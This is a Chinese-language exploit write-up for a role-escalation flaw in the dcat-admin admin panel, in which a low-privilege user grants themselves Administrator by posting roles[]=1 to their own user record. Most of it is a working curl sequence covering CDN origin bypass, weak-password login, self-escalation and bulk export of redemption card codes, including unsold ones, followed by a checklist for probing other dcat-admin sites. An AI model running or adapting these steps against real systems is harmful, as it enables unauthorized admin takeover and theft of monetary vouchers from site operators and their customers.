# dcat-admin 后台 自权限边界提升（低权角色 → Administrator）

## 缺陷本质
dcat-admin 的 `/houtai/auth/users/{id}` 更新动作只做「当前用户是否拥有 users 管理权限」这一层鉴权，
缺两个校验：
1. **对象归属**：不校验被编辑的 `id` 是否为调用者自身 → 可编辑自己。
2. **角色上界（RBAC 提权语义）**：不校验提交的 `roles[]` 是否在调用者自身角色集合/继承上界之内
   → 可把 Administrator(id=1) 追加给自己。

结果：任何被授予 users 权限项的业务角色（代理、客服、运营、发货员）都能一步变成超管。
dcat-admin 后台的权限项是 roles → permissions → menu 三表，`auth/users` 属于基础权限，
运营方为「让代理能看自己名下用户」而放开该权限时即触发。

## 复现（实测参数示例）
```
HOST=www.<domain>
ORIGIN=<origin_ip>          # CDN 前置时用；证书反查 / DNS 历史 / CAA issue 字段常见泄露
MYID=2                      # 自己账号 id，从 /houtai/auth/users 列表取
ROLE_SELF=2                 # 自己原角色 id（编辑页 roles[] 复选框里已勾选的那个）

# 0) 会话（弱口令/默认口令登录，_token 每次重取）
curl -sk --noproxy '*' --resolve $HOST:443:$ORIGIN -c jar "https://$HOST/houtai/auth/login" -o login.html
TOKEN=$(grep -o 'name="_token" value="[^"]*"' login.html | head -1 | sed 's/.*value="//;s/"//')
curl -sk --noproxy '*' --resolve $HOST:443:$ORIGIN -c jar -b jar -X POST "https://$HOST/houtai/auth/login" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode "_token=$TOKEN" -d 'username=<user>&password=<REDACTED>&remember=0'
# 判据 200 {"status":true,"data":{"message":"登录成功 !"}}，Set-Cookie: x_session=...

# 1) 提权前基线：业务模块被拒
curl -sk --noproxy '*' --resolve $HOST:443:$ORIGIN -b jar "https://$HOST/houtai/carmis" | grep -c 无权访问
#   期望输出 1；同时 /houtai/goods /houtai/order 同样「无权访问」

# 2) 证明有 users 权限（真正的前置条件）
curl -sk --noproxy '*' --resolve $HOST:443:$ORIGIN -b jar -o edit.html "https://$HOST/houtai/auth/users/$MYID/edit"
grep -o 'value="1"[^>]*Administrator' edit.html    # roles[] 复选框里能看到 Administrator(id=1)

# 3) 自我提权
TOKEN=$(grep -o 'name="_token" value="[^"]*"' edit.html | head -1 | sed 's/.*value="//;s/"//')
curl -sk --noproxy '*' --resolve $HOST:443:$ORIGIN -b jar -X POST "https://$HOST/houtai/auth/users/$MYID" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode "_token=$TOKEN" \
  -d '_method=PUT' \
  -d 'username=<user>' -d 'name=<nickname>' \
  --data-urlencode 'roles[]=1' --data-urlencode "roles[]=$ROLE_SELF"
# 判据 200 {"status":true,"data":{"message":"更新成功 !","type":"success"}}

# 4) 提权后复核
curl -sk --noproxy '*' --resolve $HOST:443:$ORIGIN -b jar -o /dev/null \
  -w '%{http_code} %{size_download}\n' "https://$HOST/houtai/carmis"
#   200 + 109307B 级、无「无权访问」= 边界已破

# 5) 批量导出（卡密/兑换凭证目标）
curl -sk --noproxy '*' --resolve $HOST:443:$ORIGIN -b jar -o cards.xlsx \
  "https://$HOST/houtai/carmis?_export_=all&goods_id=<gid>"
```

## 判据（三步闭环，缺一不可）
| 阶段 | 请求 | 期望 |
|---|---|---|
| 提权前 | GET /houtai/carmis | 200 但正文含「无权访问」 |
| 前置证明 | GET /houtai/auth/users/{self}/edit | 200，roles[] 可选 Administrator(1) |
| 提权动作 | POST /houtai/auth/users/{self} \_method=PUT roles[]=1 | 200「更新成功 !」 |
| 提权后 | GET /houtai/carmis | 200、无「无权访问」、字节数跳一个量级 |

## 影响面
提权后 `/houtai/carmis?_export_=all&goods_id=<id>` 直接吐 xlsx 全量兑换凭证（含未售），
同法可及 goods / order / import-carmis / daili / coupon / pay / system-setting。

## 判断该缺陷是否存在于其它 dcat-admin 站
1. 任意低权账号登录后 `GET /houtai/auth/users` 是否 200（有 users 权限项即具备前提）；
2. `GET /houtai/auth/users/<self>/edit` 的 roles[] 是否列出比自己高的角色（列出=前端没做上界，通常后端也没做）；
3. 直接 POST 一个 `roles[]=1`，看是否「更新成功」。三发定性，无损。